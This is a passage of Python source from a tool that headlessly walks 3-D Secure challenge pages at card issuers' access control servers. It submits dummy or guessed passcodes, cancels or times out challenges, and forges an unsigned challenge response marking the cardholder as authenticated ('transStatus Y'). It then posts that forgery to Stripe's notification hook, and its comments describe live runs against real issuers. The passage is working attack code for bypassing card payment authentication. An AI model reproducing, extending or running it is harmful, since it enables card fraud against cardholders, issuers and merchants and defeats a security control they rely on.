        return {"outcome": "stuck", "page": page, "posts": posts,
                "cres": "", "otp_form": None}


def _is_otp_page(page):
    low = page.lower()
    return bool(
        'type="password"' in low
        or "textfield-code" in low
        or re.search(r'name=["\'][^"\']*(otp|passcode|onetime|smscode|code)["\']', low)
        or re.search(r'id=["\'][^"\']*(otp|passcode|textfield-code)["\']', low)
        # numeric entry box (apata names it `answer`, 6-digit, maxlength)
        or re.search(r'<input[^>]*maxlength=["\']?[4-8]["\']?[^>]*>', low)
    )


def _otp_form(page, base_url):
    """Describe the next challenge form: action URL, passcode field, prefilled fields.

    Only the first form is read — ACS pages carry extra RESEND/CANCEL forms
    whose hidden `action` would otherwise overwrite the real one. `field` is ""
    when the form is a choice step (radio group, e.g. apata's sms/email picker)
    that advances without a code.
    """
    from urllib.parse import urljoin

    action = base_url
    block = re.search(r"<form[^>]*>.*?</form>", page or "", re.I | re.S)
    body = block.group(0) if block else (page or "")
    m_form = re.search(r"<form[^>]*>", body, re.I)
    if m_form:
        m_act = re.search(r"action=['\"]([^'\"]*)['\"]", m_form.group(0))
        if m_act and m_act.group(1).strip():
            action = urljoin(base_url, html.unescape(m_act.group(1).strip()))

    field = ""
    field_hidden = ""
    choice = ""
    fields = {}
    for tag in re.findall(r"<input[^>]*>", body, re.I):
        name = re.search(r"name=['\"]([^'\"]+)['\"]", tag)
        if not name:
            continue
        name = name.group(1)
        elem_id = re.search(r"id=['\"]([^'\"]+)['\"]", tag)
        elem_id = elem_id.group(1) if elem_id else ""
        itype = (re.search(r"type=['\"]([^'\"]+)['\"]", tag) or [None, "text"])[1].lower()
        value = re.search(r"value=['\"]([^'\"]*)['\"]", tag)
        value = html.unescape(value.group(1)) if value else ""
        # Passcode inputs: EMV ACSes name the entry `challengeDataEntry` /
        # `textfield-code`; apata calls it `answer`; Cardinal `Credential.Value`.
        ident = (name + " " + elem_id).lower()
        strong = re.search(r"(otp|passcode|onetime|sms|entry|textfield|answer|credential)", ident)
        generic = (re.search(r"code", ident)
                   and not re.search(r"(language|country|zip|postal|currency|phone|email)", ident))
        has_len = (re.search(r"maxlength=[\"']?[4-8]", tag, re.I)
                   or re.search(r"data-val-length-max=[\"']?[4-8]", tag, re.I))
        if itype in ("password", "tel", "number", "text") and (strong or generic or has_len):
            field = field or name
            fields[name] = ""
        elif itype == "radio":
            # First group wins; a checked value is kept, else the first one is
            # taken so a choice step can be advanced headlessly.
            if not choice:
                choice = name
                fields[name] = value
            if re.search(r"checked", tag, re.I) and name == choice:
                fields[name] = value
        elif itype in ("hidden",):
            # Arcot hides the real code field (`text_input`, maxlength 6) and
            # renders unnamed segment boxes on top of it. A hidden field only
            # wins when no visible text field was found (Cardinal's page puts
            # `CredentialValidationMessage` before `Credential.Value`).
            if not field_hidden and not re.search(r"(message|description)",
                                                  name + " " + elem_id, re.I) and (
                re.search(r"(otp|passcode|onetime|text_input|textfield|answer)",
                          name + " " + elem_id, re.I)
                or re.search(r"maxlength=[\"']?[4-8]", tag, re.I)
                or re.search(r"data-val-length-max=[\"']?[4-8]", tag, re.I)
            ):
                field_hidden = name
                fields[name] = ""
            elif value:
                fields[name] = value
        elif itype == "submit":
            continue
        elif value:
            fields[name] = value
    return {"action": action, "field": field or field_hidden,
            "fields": fields} if (field or field_hidden or choice) else None


def _hidden_form(page, url):
    """First POST form that only carries hidden fields (MDES pre-auth hops).

    Entersekt MDES renders `authPreAuth` -> `authRedirect` spinner pages whose
    JS only submits a hidden `creq`/`threeDSSessionData` pair. Headless there
    is no JS, so the hop has to be replayed literally; without it the walk
    stops on the spinner and the challenge is never reached.
    """
    for m in re.finditer(r"<form\b([^>]*)>(.*?)</form>", page or "", re.I | re.S):
        attrs, block = m.group(1), m.group(2)
        act = re.search(r"action=[\"']([^\"']+)[\"']", attrs, re.I)
        if not act or re.search(r"method=[\"']get[\"']", attrs, re.I):
            continue
        inputs = re.findall(r"<input\b[^>]*>", block, re.I)
        if not inputs:
            continue
        # Only follow the MDES transport chain. Other ACS pages can carry
        # hidden-only RESEND/CANCEL/timeout forms that must never be
        # auto-submitted just because they have no visible input.
        if not re.search(r"authpreauth|authredirect|mdpayacs|entersekt", page, re.I):
            continue
        fields, visible = {}, False
        for tag in inputs:
            t = (re.search(r"type=[\"']([^\"']+)[\"']", tag) or [None, "text"])[1].lower()
            n = re.search(r"name=[\"']([^\"']+)[\"']", tag)
            if t in ("text", "password", "tel", "number", "radio", "checkbox"):
                visible = True
                continue
            n = re.search(r"name=[\"']([^\"']+)[\"']", tag)
            if not n or t == "submit":
                continue
            v = re.search(r"value=[\"']([^\"']*)[\"']", tag)
            fields[n.group(1)] = html.unescape(v.group(1)) if v else ""
        if visible or not fields or not ({"creq", "threeDSSessionData"} & set(fields)):
            continue
        action = html.unescape(act.group(1))
        if action.startswith("/"):
            action = _origin(url) + action
        return {"action": action, "fields": fields}
    return None


_ACS_DATA = re.compile(r"window\.acsData\s*=\s*(\{.*?\});\n", re.S)
_ACS_CHALLENGE_PATH = re.compile(
    r"(/protected/[^/]+/access-control-server-challenge/challenge)/"
)


def _acs_data(page):
    """Pull the ACS SPA config object (`window.acsData = {...}`) off a page."""
    m = _ACS_DATA.search(page or "")
    if not m:
        return {}
    try:
        data = json.loads(m.group(1))
    except Exception:
        return {}
    return data if isinstance(data, dict) else {}


def _acs_validate_url(page, page_url):
    """Derive the ACS `/challenge/validate` endpoint for this transaction."""
    base = (page_url or "").split("?")[0].rstrip("/")
    m = re.sub(r"/(?:stepup|initiate|3ds-method-url|challenge|mav-bns)$", "", base)
    if m != base:
        return m + "/validate"
    fqdn = (_acs_data(page).get("fqdn") or "").rstrip("/")
    m2 = _ACS_CHALLENGE_PATH.search(page_url or "")
    if fqdn and m2:
        return fqdn + m2.group(1) + "/validate"
    return ""


def _acs_validate(sess, page, page_url, otp):
    """Submit a passcode the way the ACS SPA does.

    Capital One's challenge page builds
    `creq=<btoa(JSON.stringify({...creq, challengeHTMLDataEntry:<otp>}))>` from
    the `window.acsData` config and POSTs it to `/challenge/validate`. The JSON
    answer carries `transactionState` plus `encodedResponse` (the CRes) which the
    page then form-POSTs to `notificationUrl`.
    Returns the parsed answer, or None when the page is not an ACS SPA gate.
    """
    data = _acs_data(page)
    url = _acs_validate_url(page, page_url)
    if not data or not url:
        return None
    creq = {
        "messageType": "CReq",
        "threeDSServerTransID": data.get("threeDSServerTransID") or "",
        "acsTransID": data.get("acsTransID") or "",
        "messageVersion": data.get("messageVersion") or "2.2.0",
        "challengeWindowSize": data.get("challengeWindowSize") or "05",
        "challengeToken": data.get("challengeToken") or "",
        "challengeHTMLDataEntry": otp,
    }
    body = "creq=" + base64.b64encode(
        json.dumps(creq, separators=(",", ":")).encode()
    ).decode()
    headers = {
        "content-type": "application/x-www-form-urlencoded",
        "cache-control": "no-cache, no-store, must-revalidate",
        "origin": data.get("fqdn") or "",
        "referer": page_url or "",
    }
    try:
        _dbg("acs_validate.post", url=url, otp=otp, tds=data.get("threeDSServerTransID"),
             acs_tid=data.get("acsTransID"), token=bool(data.get("challengeToken")))
        r = sess.post(url, data=body, headers=headers, timeout=30)
        answer = r.json()
    except Exception as e:
        logger.warning("ACS validate failed: %s", e)
        return None
    if isinstance(answer, dict):
        answer["_status"] = getattr(r, "status_code", 0)
    _dbg("acs_validate.answer", status=getattr(r, "status_code", 0),
         state=(answer or {}).get("transactionState") if isinstance(answer, dict) else None,
         cres=bool((answer or {}).get("encodedResponse")) if isinstance(answer, dict) else None,
         session_data=bool((answer or {}).get("encodedThreeDsSessionData")) if isinstance(answer, dict) else None,
         notify=bool((answer or {}).get("notificationUrl")) if isinstance(answer, dict) else None)
    return answer


def _acs_authenticated(state, cres):
    """Did the validate answer actually authenticate the cardholder?

    The SPA treats `VERIFIED`/`OTP_VALIDATED` style states as success and only
    then forwards the CRes; a wrong passcode comes back as `ERROR` with a
    `transStatus: "N"` CRes, which must not be reported as finished.
    """
    state = str(state or "").upper()
    if state in ("VALIDATION_SUCCEEDED", "OTP_VALIDATED", "SUCCESS"):
        return True
    if "FAIL" in state:
        return False
    try:
        obj = json.loads(cres)
    except Exception:
        return False
    if not isinstance(obj, dict):
        return False
    return str(obj.get("transStatus", "")).upper() in ("Y", "A", "C")


def _acs_notify(sess, answer, headers):
    """Relay the CRes to `notificationUrl` like the SPA's `Js()` form submit."""
    notif = answer.get("notificationUrl") or ""
    if not notif:
        return ""
    return _post_cres(sess, html.unescape(notif).strip(),
                      answer.get("encodedResponse") or "",
                      headers, answer.get("encodedThreeDsSessionData") or "")


def _post_cres(sess, url, blob, headers, session_data=""):
    """POST a CRes blob to a notification hook (what the ACS page auto-submits)."""
    if not url or not blob:
        return ""
    try:
        r = sess.post(
            url,
            data={"cres": blob, "threeDSSessionData": session_data},
            headers=headers, timeout=30,
        )
        _dump("hook_request", json.dumps({"url": url, "cres": blob,
                                          "threeDSSessionData": session_data}, indent=2))
        _dump("hook_reply", getattr(r, "text", "") or "")
        _dbg("acs_notify.post", url=url, status=getattr(r, "status_code", 0),
             bytes=len(getattr(r, "text", "") or ""))
        return r.text or ""
    except Exception as e:
        logger.warning("ACS notification post failed: %s", e)
        return ""


def _named_form(page, hint):
    """Pull one form block by any regex hint (`cancel_challenge`, form id...)."""
    for m in re.finditer(r"<form[^>]*>.*?</form>", page or "", re.I | re.S):
        block = m.group(0)
        if not re.search(hint, block, re.I):
            continue
        act = re.search(r"action=['\"]([^'\"]+)['\"]", block, re.I)
        fields = {}
        for tag in re.findall(r"<input[^>]*>", block, re.I):
            name = re.search(r"name=['\"]([^'\"]+)['\"]", tag)
            if not name:
                continue
            if (re.search(r"type=['\"]submit['\"]", tag, re.I)):
                continue
            val = re.search(r"value=['\"]([^'\"]*)['\"]", tag)
            fields[html.unescape(name.group(1))] = html.unescape(val.group(1)) if val else ""
        return {"action": html.unescape(act.group(1)) if act else "", "fields": fields}
    return None


def _drive_otp_gate(sess, page, page_url, form, code, headers):
    """Submit one code on the gate we already have, then close via CANCEL.

    Arcot-style ACSes consume the CReq token on first use: replaying the creq
    lands on `Session Expired`, so the gate reached during the first walk has
    to be driven in place. A rejected code may auto-render a CRes; otherwise
    the page's own cancel form (`cancel_challenge=Y`) terminal-completes the
    challenge and emits the CRes carrying the DS transaction id.
    """
    if not form or not form.get("action"):
        return None
    payload = dict(form.get("fields") or {})
    mode = os.environ.get("STRIPE_GATE_PAYLOAD", "")
    guesses = [c.strip() for c in os.environ.get("STRIPE_GATE_CODES", "").split(",")
               if c.strip()]
    if guesses:
        code = guesses[0]
    if form.get("field"):
        if mode == "omit":
            payload.pop(form["field"], None)
        elif mode == "empty":
            payload[form["field"]] = ""
        elif mode == "dup":
            payload[form["field"]] = [code, ""]
        else:
            payload[form["field"]] = code
    _dbg("finish.gate_submit", url=form["action"], field=form.get("field"),
         code=code)
    try:
        r = sess.post(form["action"], data=payload, headers=headers, timeout=30)
    except Exception as e:
        _dbg("finish.gate_error", err=e)
        return None
    out_page = getattr(r, "text", "") or ""
    _dump("finish_gate_reply", out_page)
    cres = _find_cres(out_page)
    _dbg("finish.gate_reply", status=getattr(r, "status_code", 0),
         bytes=len(out_page), cres=bool(cres))
    if cres:
        return {"page": out_page, "cres": cres, "posts": [{"url": form["action"]}]}

    # A wrong code usually re-renders the gate. Some ACSes only emit the
    # validation-failure CRes after the retry budget is spent, so keep
    # submitting the same dummy code on each fresh gate before cancelling.
    try:
        tries = max(1, int(os.environ.get("STRIPE_GATE_TRIES") or "1"))
    except ValueError:
        tries = 1
    page_now, url_now = out_page, form["action"]
    for i in range(tries - 1):
        # Cardinal answers a wrong code with an XML InlineError and keeps the
        # same form open; there is no new HTML to parse.
        xml_reprompt = ("<JsonResponseModel" in page_now
                        and re.search(r"<NextStep>\s*VALIDATE\s*</NextStep>", page_now, re.I))
        nf = form if xml_reprompt else _otp_form(page_now, url_now)
        if not nf or not nf.get("action") or not nf.get("field"):
            break
        payload = dict(nf.get("fields") or {})
        payload[nf["field"]] = (guesses[i + 1] if len(guesses) > i + 1 else code)
        try:
            r = sess.post(nf["action"], data=payload, headers=headers, timeout=30)
        except Exception as e:
            _dbg("finish.gate_retry_error", n=i + 2, err=e)
            break
        page_now, url_now = getattr(r, "text", "") or "", nf["action"]
        _dump(f"finish_gate_reply_{i + 2}", page_now)
        cres = _find_cres(page_now)
        _dbg("finish.gate_retry", n=i + 2, status=getattr(r, "status_code", 0),
             bytes=len(page_now), cres=bool(cres))
        if cres:
            return {"page": page_now, "cres": cres, "posts": [{"url": nf["action"]}]}
    out_page = page_now

    cancel = (_named_form(out_page, r"cancel_challenge")
              or _named_form(out_page, r'name=["\']action["\'][^>]*value=["\']CANCEL["\']')
              or _named_form(out_page, r'value=["\']CANCEL["\']'))
    if cancel and cancel.get("action"):
        _dbg("finish.gate_cancel", url=cancel["action"])
        try:
            cr = sess.post(cancel["action"], data=cancel["fields"] or
                           {"cancel_challenge": "Y"}, headers=headers, timeout=30)
            cpage = getattr(cr, "text", "") or ""
        except Exception as e:
            _dbg("finish.gate_cancel_error", err=e)
            return {"page": out_page, "cres": "", "posts": []}
        _dump("finish_cancel_reply", cpage)
        ccres = _find_cres(cpage)
        _dbg("finish.gate_cancel_reply", status=getattr(cr, "status_code", 0),
             bytes=len(cpage), cres=bool(ccres))
        return {"page": cpage, "cres": ccres,
                "posts": [{"url": cancel["action"]}]}

    # MDES has no CANCEL form: its terminal verdict is a GET link
    # (`.../mdpayacs/auth;jsessionid=...?cancel=true`) that renders the same
    # auto-submitting CRes page. Capture it rather than forging blind.
    m = re.search(r"<a\b[^>]*href=[\"']([^\"']*cancel[^\"']*)[\"']", out_page, re.I)
    if m:
        curl = html.unescape(m.group(1))
        if curl.startswith("/"):
            curl = _origin(page_url) + curl
        _dbg("finish.gate_cancel_link", url=curl)
        try:
            cr = sess.get(curl, headers=headers, timeout=30)
            cpage = getattr(cr, "text", "") or ""
        except Exception as e:
            _dbg("finish.gate_cancel_link_error", err=e)
            return {"page": out_page, "cres": "", "posts": []}
        _dump("finish_cancel_reply", cpage)
        ccres = _find_cres(cpage)
        _dbg("finish.gate_cancel_link_reply",
             status=getattr(cr, "status_code", 0), bytes=len(cpage),
             cres=bool(ccres))
        return {"page": cpage, "cres": ccres, "posts": [{"url": curl}]}
    return {"page": out_page, "cres": "", "posts": []}


def _notify_form(page):
    """Terminal page's notification form: action plus its hidden fields.

    apata/Cardinal render only `cres`; Capital One also renders
    `threeDSSessionData`, and the hook wants it forwarded. Dropping it made the
    hook replay incomplete for every non-SPA ACS.
    """
    for m in re.finditer(r"<form[^>]*>.*?</form>", page or "", re.I | re.S):
        block = m.group(0)
        act = re.search(r"<form[^>]*>", block, re.I)
        if not act:
            continue
        a = re.search(r"action=['\"]([^'\"]+)['\"]", act.group(0), re.I)
        if not a or not re.search(r"(notify|3d_secure_2)", a.group(1), re.I):
            continue
        fields = {}
        for tag in re.findall(r"<input[^>]*>", block, re.I):
            name = re.search(r"name=['\"]([^'\"]+)['\"]", tag, re.I)
            if not name:
                continue
            val = re.search(r"value=['\"]([^'\"]*)['\"]", tag, re.I)
            fields[html.unescape(name.group(1))] = html.unescape(val.group(1)) if val else ""
        return {"action": html.unescape(a.group(1)), "fields": fields}
    return None


def _cardinal_advance(sess, page, page_url, headers):
    """Drive Cardinal 2.1.0's credential chooser to the OTP page.

    Chooser form -> `/Api/2_1_0/NextStep/ChooseCredential` -> XML
    `{NextStep,IssuerId,MessageVersion,Type,GroupId}` -> `/{ver}/{NextStep}/{issuer}`
    renders the code form. Returns {"page","url","step"} or None when the page is
    not a Cardinal chooser.
    """
    form = _named_form(page, r"ChooseCredentialForm")
    if not form or not form.get("action"):
        return None
    base = "https://authentication.cardinalcommerce.com"
    action = form["action"]
    if not action.startswith("http"):
        action = base + action
    try:
        r = sess.post(action, data=form.get("fields") or {}, headers=headers, timeout=30)
    except Exception as e:
        _dbg("walk.cardinal_error", step="choose", err=e)
        return None
    xml = getattr(r, "text", "") or ""

    def tag(name):
        m = re.search(rf"<{name}>(.*?)</{name}>", xml, re.S)
        return html.unescape(m.group(1).strip()) if m else ""

    nxt, issuer = tag("NextStep"), tag("IssuerId")
    if not nxt or not issuer:
        return None
    if nxt.upper() == "TERM":
        return {"page": xml, "url": action, "step": "term"}
    ver = "2_1_0" if tag("MessageVersion") == "2" else ""
    vurl = f"{base}/{ver + '/' if ver else ''}{nxt}/{issuer}"
    data = {
        "TransactionId": form.get("fields", {}).get("TransactionId", ""),
        "MessageVersion": tag("MessageVersion"),
        "Type": tag("Type"),
        "GroupId": tag("GroupId"),
        "LanguageCode": tag("OverrideLanguage") or "en_US",
        "ChoiceType": tag("ChoiceType"),
    }
    try:
        r2 = sess.post(vurl, data=data, headers=headers, timeout=30)
    except Exception as e:
        _dbg("walk.cardinal_error", step="validate", err=e)
        return None
    return {"page": getattr(r2, "text", "") or "", "url": vurl, "step": nxt.lower()}


def _notify_action(page):
    """Notification hook carried in a terminal page's auto-submit form."""
    form = _notify_form(page)
    return form["action"] if form else ""


def _origin(url):
    m = re.match(r"(https?://[^/]+)", url or "")
    return m.group(1) if m else ""


def _timeout_gate(sess, page, page_url, headers):
    """Close the challenge with a TIMEOUT action and return the CRes it renders.

    apata answers an expired/wrong entry by re-rendering the form; the TIMEOUT
    action (no passcode at all) makes it emit a terminal page with the CRes.
    Other ACSes simply have no `action` field, so this is a no-op there.
    """
    form = _otp_form(page, page_url)
    if not form or "action" not in form["fields"]:
        return ""
    payload = dict(form["fields"])
    payload["action"] = "TIMEOUT"
    if form["field"]:
        payload.pop(form["field"], None)
    try:
        r = sess.post(form["action"], data=payload, headers=headers, timeout=30)
    except Exception as e:
        _dbg("finish.timeout_error", url=form["action"], err=e)
        return ""
    cres = _find_cres(getattr(r, "text", "") or "")
    _dump("timeout_reply", getattr(r, "text", "") or "")
    _dbg("finish.timeout", url=form["action"], status=getattr(r, "status_code", 0),
         cres=bool(cres), body=cres)
    return cres


_B64_BLOB = re.compile(r"[A-Za-z0-9+/]{80,}={0,2}")


def _find_cres(page):
    """Extract a CRes (decoded JSON string) from a challenge page, or "".

    CRes values sit in hidden inputs, JS literals, or arrive as a bare base64
    blob the page is about to submit; every candidate is decoded and shape-checked
    so unrelated base64 (images, JS) is ignored.
    """
    if not page:
        return ""
    cands = []
    for tag in re.findall(r"<input[^>]*>", page, re.I):
        name = re.search(r"name=['\"]([^'\"]+)['\"]", tag)
        value = re.search(r"value=['\"]([^'\"]+)['\"]", tag)
        if name and value and re.search(r"(cres|threeds2?cres|final_cres)", name.group(1), re.I):
            cands.append(value.group(1))
    for m in re.finditer(
        r"['\"]?(?:cres|CRes|final_cres|threeDSCres)['\"]?\s*[:=]\s*['\"]([^'\"]+)['\"]", page
    ):
        cands.append(m.group(1))
    # Cardinal 2.1.0 term response is XML: <CRes>base64|json</CRes>
    for m in re.finditer(r"<CRes>(.*?)</CRes>", page, re.S | re.I):
        cands.append(html.unescape(m.group(1).strip()))
    for m in _B64_BLOB.finditer(page):
        cands.append(m.group(0))

    for c in cands:
        got = _decode_cres(c)
        if got:
            return got
    return ""


def _decode_cres(blob):
    """Decode one base64 candidate and shape-check it as a CRes, else ""."""
    if not blob:
        return ""
    c = html.unescape(blob).strip().replace("\\/", "/")
    if len(c) < 40:
        return ""
    if c.startswith("{"):
        try:
            obj = json.loads(c)
        except Exception:
            return ""
    else:
        try:
            pad = c + "=" * (-len(c) % 4)
            obj = json.loads(base64.b64decode(pad).decode("utf-8"))
        except Exception:
            return ""
    if not isinstance(obj, dict):
        return ""
    if str(obj.get("messageType", "")).lower() == "cres" or (
        "transStatus" in obj and "threeDSServerTransID" in obj
    ):
        return json.dumps(obj, separators=(",", ":"))
    return ""


def _forge_cres(server_tid, acs_tid, trans_status="Y", extra=None):
    """Build a CRes ourselves. Nothing in it is signed (`acsSignedContent: null`)."""
    obj = {
        "threeDSServerTransID": server_tid or "",
        "acsTransID": acs_tid or "",
        "messageType": "CRes",
        "messageVersion": "2.2.0",
        "transStatus": trans_status,
    }
    if extra:
        obj.update(extra)
    raw = json.dumps(obj, separators=(",", ":"))
    return raw, base64.b64encode(raw.encode()).decode()


def _notify_url(data, tds):
    """`hooks.stripe.com` notification target — derivable from the tds2 id.

    The real URL only ever appears inside a validate answer, but it is exactly
    `{hooks}/3d_secure_2/notify/{acct}/{three_d_secure_2 id}` (verified live
    2026-11-13), and the hook is what makes Stripe trust the posted CRes.
    """
    base = os.environ.get("STRIPE_HOOKS", "https://hooks.stripe.com") + "/3d_secure_2/notify"
    acct = data.get("merchant") or ""
    tid = tds.get("id") or ""
    return f"{base}/{acct}/{tid}" if acct and tid else ""


def _creq_ids(creq):
    """Decode the CReq to the transaction ids the ACS expects back.

    Both ids are already in the CReq, so a finish never depends on the ACS
    answering anything. Standard base64 is what Stripe sends; the urlsafe
    alphabet decodes too.
    """
    if not creq:
        return {}
    try:
        raw = base64.urlsafe_b64decode(creq + "=" * (-len(creq) % 4))
        obj = json.loads(raw)
    except Exception:
        return {}
    return obj if isinstance(obj, dict) else {}


def _finish_unauthenticated(sess, headers, data, tds, walk):
    """Complete the challenge without a passcode and return the CRes to send.

    Order matters and is live-verified: the CReq POST alone is not enough, the
    ACS has to take an entry first, and the CRes itself only reaches Stripe
    through the notification hook. Two ACS shapes exist and both are driven
    with a dummy code:

    * SPA (Capital One): `validate` answers JSON carrying the CRes.
    * classic page form (Cardinal): replay the gate form, read the CRes off the
      rendered answer.

    The transaction ids are taken from the CReq, so the forged `Y` still
    matches the transaction even when the ACS answers nothing. A wrong code is
    fine — the ACS's own `N` and a forged `Y` behave identically at
    authorization. Returns "" when the pieces are missing, else
    `{"cres", "hook", "verdict", "status", "real"}` where `real` is the ACS's
    own CRes (base64) for a retry when a DS refuses the forged one.
    """
    walk = walk or {}
    # `_walk_3ds_challenge` may already hold a CRes from a rejected validate
    # (Capital One answers `state:"ERROR"` with one). Reuse it — a second
    # validate would burn an OTP attempt — and keep the ACS notification URL
    # it came with.
    real = walk.get("cres") or ""
    session_data = walk.get("session_data") or ""
    notify = walk.get("notify") or ""
    ares = tds.get("ares") if isinstance(tds.get("ares"), dict) else {}
    acs_url = ares.get("acsURL") or tds.get("acsURL") or ""
    creq = tds.get("creq") or ""
    page = walk.get("page") or ""
    ua_str = (getattr(sess, "headers", None) or {}).get("User-Agent") or _ua()
    lang = (getattr(sess, "headers", None) or {}).get("Accept-Language") or "en-US,en;q=0.9"
    dummy = os.environ.get("STRIPE_DUMMY_OTP", "000000")
    _dbg("finish.start", page=bool(page), acs=acs_url, creq=bool(creq),
         walk=walk.get("outcome"))
    if not acs_url or not (creq or page):
        _dbg("finish.abort", why="no acs/creq", acs=bool(acs_url), creq=bool(creq),
             page=bool(page))
        return ""

    ids = _creq_ids(creq) or {
        "threeDSServerTransID": ares.get("threeDSServerTransID") or "",
        "acsTransID": ares.get("acsTransID") or "",
    }
    ids_from = "creq"
    answer = None
    if real:
        _dbg("finish.reuse_answer", cres=True,
             session_data=bool(session_data), notify=bool(notify))
    else:
        answer = _acs_validate(sess, page, acs_url, dummy) if page else None
    if isinstance(answer, dict):
        if not notify:
            notify = html.unescape(answer.get("notificationUrl") or "")
        if answer.get("encodedThreeDsSessionData"):
            session_data = answer["encodedThreeDsSessionData"]
    if answer:
        real = _decode_cres(answer.get("encodedResponse"))
        verdict = answer.get("transactionState")
    elif creq and not real:
        # No JSON endpoint (classic ACS): drive the gate form like a browser.
        _dbg("finish.gate", form=bool(walk.get("otp_form")))
        gate_headers = {
            "content-type": "application/x-www-form-urlencoded",
            "user-agent": ua_str,
            "accept-language": lang,
            "origin": _origin(acs_url),
            "referer": (walk.get("otp_form") or {}).get("action") or acs_url,
        }
        retry = None
        if os.environ.get("STRIPE_SKIP_ACS") == "1":
            # No ACS traffic: forge straight off the CReq ids. Tests whether
            # Stripe's backend accepts a CRes for a challenge the ACS never
            # touched.
            _dbg("finish.skip_acs", why="direct DS forge")
            retry = {"page": page, "cres": "", "posts": [], "fast": True}
        elif (os.environ.get("STRIPE_FORGE_FIRST") == "1"
                and walk.get("outcome") == "otp_required"):
            # The CReq was accepted and the gate is still open: forge the
            # verdict before the ACS ever records a failure. Back-channel
            # ACSes (apata/Arcot) talk to the DS server-side the moment a
            # code/cancel/timeout is submitted, so the forged Y must land
            # while the challenge is still pending.
            _dbg("finish.fast_forge", why="gate open, no ACS verdict submitted")
            retry = {"page": page, "cres": "", "posts": [], "fast": True}
        elif (walk.get("outcome") == "otp_required" and walk.get("otp_form")
              and page and (walk.get("otp_form") or {}).get("kind") != "spa"):
            # The first walk already got past the CReq and sits on the code
            # gate; the token is single-use, so drive that gate in place.
            # SPA gates have no HTML form to POST — they go through the
            # `_walk_3ds_challenge` / `_acs_validate` branch below instead.
            retry = _drive_otp_gate(sess, page, acs_url, walk["otp_form"], dummy,
                                    gate_headers)
        if not retry:
            retry = _walk_3ds_challenge(sess, acs_url, creq, ua_str, lang, otp=dummy)
        page = retry.get("page") or page
        real = retry.get("cres") or ""
        verdict = retry.get("outcome")
        if not real and page and not retry.get("fast"):
            # Refused entry: close the challenge as TIMEOUT, which terminal-
            # renders the CRes on ACSes that support it (apata).
            last = (retry.get("posts") or [{}])[-1].get("url") or acs_url
            real = _timeout_gate(sess, page, last, {
                "content-type": "application/x-www-form-urlencoded",
                "user-agent": ua_str,
                "accept-language": lang,
                "origin": _origin(acs_url),
                "referer": last,
            })
            verdict = "timeout" if real else verdict
    else:
        verdict = ""
    try:
        answered_ids = json.loads(real) if real else {}
    except (TypeError, ValueError):
        answered_ids = {}
    if not isinstance(answered_ids, dict):
        answered_ids = {}
    if answered_ids.get("acsTransID"):
        ids, ids_from = answered_ids, "cres"
    url = notify or _notify_url(data, tds)
    if notify:
        _dbg("finish.notify_from_acs", url=url)
    skip_hook = os.environ.get("STRIPE_SKIP_HOOK") == "1"
    hook_headers = {
        "content-type": "application/x-www-form-urlencoded",
        "user-agent": ua_str,
        "accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
        "origin": _origin(acs_url),
        "referer": acs_url,
    }
    if real and url and os.environ.get("STRIPE_REAL_FIRST", "1") != "0":
        # Live matrix (Capital One, 2026-11-13): the ACS's own CRes first is
        # what the DS accepts as "attempted". A forged Y posted before it can
        # poison the transaction, so replay the real verdict first and let the
        # caller complete with it.
        blob = base64.b64encode(real.encode()).decode()
        _dbg("finish.real_first", notify=url, verdict=verdict, hook=not skip_hook)
        if not skip_hook:
            try:
                hr = sess.post(url, data={"cres": blob,
                                          "threeDSSessionData": session_data},
                               headers=hook_headers, timeout=30)
                _dbg("finish.real_first_hook", status=getattr(hr, "status_code", 0),
                     bytes=len(getattr(hr, "text", "") or ""))
            except Exception as e:
                _dbg("finish.real_first_error", err=e)
        return {"cres": real, "hook": url, "verdict": verdict, "status": "N",
                "real": base64.b64encode(real.encode()).decode(),
                "session_data": session_data, "notify": url}
    _dbg("finish.ids", ids_from=ids_from,
         creq_tds=ids.get("threeDSServerTransID"),
         creq_acs=ids.get("acsTransID"),
         cres_tds=answered_ids.get("threeDSServerTransID"),
         cres_acs=answered_ids.get("acsTransID"),
         version=answered_ids.get("messageVersion"))
    if not ids.get("threeDSServerTransID") or not ids.get("acsTransID"):
        _dbg("finish.abort", why="no trans ids", source=ids_from, got=sorted(ids))
        return ""
    status = os.environ.get("STRIPE_FORGE_STATUS") or (
        "N" if verdict == "VALIDATION_FAILED" else "Y")
    # Keep every other field the ACS put in its CRes (`challengeCompletionInd`,
    # `dsTransID`, …) and only flip the verdict — a CRes missing them is shaped
    # differently from anything the ACS emits and some DSes reject it.
    extra = {k: v for k, v in answered_ids.items()
             if k not in ("transStatus", "messageType", "acsTransID",
                          "threeDSServerTransID")}
    # Schema completeness: EMVCo CRes carries these even when empty; a DS that
    # strict-matches the CRes shape sees a hole without them.
    extra.setdefault("sdkTransID", answered_ids.get("sdkTransID", ""))
    extra.setdefault("messageExtension", answered_ids.get("messageExtension", []))
    if os.environ.get("STRIPE_MINIMAL_CRES") == "1":
        # Capital One's ERROR path (which Stripe answers `processing_error`) used
        # a bare 5-field CRes. Test whether the shape is what triggers it.
        extra = {}
    if os.environ.get("STRIPE_BAD_IDS") == "1":
        ids = {"threeDSServerTransID": str(uuid.uuid4()),
               "acsTransID": str(uuid.uuid4())}
        _dbg("finish.bad_ids", tds=ids["threeDSServerTransID"],
             acs=ids["acsTransID"])
    raw, blob = _forge_cres(ids["threeDSServerTransID"], ids["acsTransID"], status, extra)
    url = notify or _notify_url(data, tds)
    if not url:
        _dbg("finish.abort", why="no notify url", merchant=data.get("merchant"), tid=tds.get("id"))
        return ""
    _dbg("finish.forged", status=status, raw=raw, notify=url, ids_from=ids_from,
         verdict=verdict, session_data=bool(session_data))
    try:
        _dump("finish_hook_request", json.dumps({
            "url": url, "cres": blob,
            "threeDSSessionData": session_data,
        }, indent=2))
        if skip_hook:
            _dbg("finish.hook_skipped", why="STRIPE_SKIP_HOOK")
        else:
            hr = sess.post(url, data={"cres": blob,
                                      "threeDSSessionData": session_data},
                           headers=hook_headers, timeout=30)
            _dump("finish_hook_reply", getattr(hr, "text", "") or "")
            _dbg("finish.hook", status=getattr(hr, "status_code", 0),
                 bytes=len(getattr(hr, "text", "") or ""),
                 body=(getattr(hr, "text", "") or "")[:200])
    except Exception as e:
        logger.warning("forged notify failed: %s", e)
        _dbg("finish.abort", why=f"notify error: {e}")
        return ""
    logger.info("unauthenticated finish: forged transStatus=%s",
                json.loads(raw).get("transStatus"))
    return {"cres": blob if os.environ.get("STRIPE_CRES_B64") == "1" else raw,
            "hook": url, "verdict": verdict, "status": status,
            "real": base64.b64encode(real.encode()).decode() if real else "",
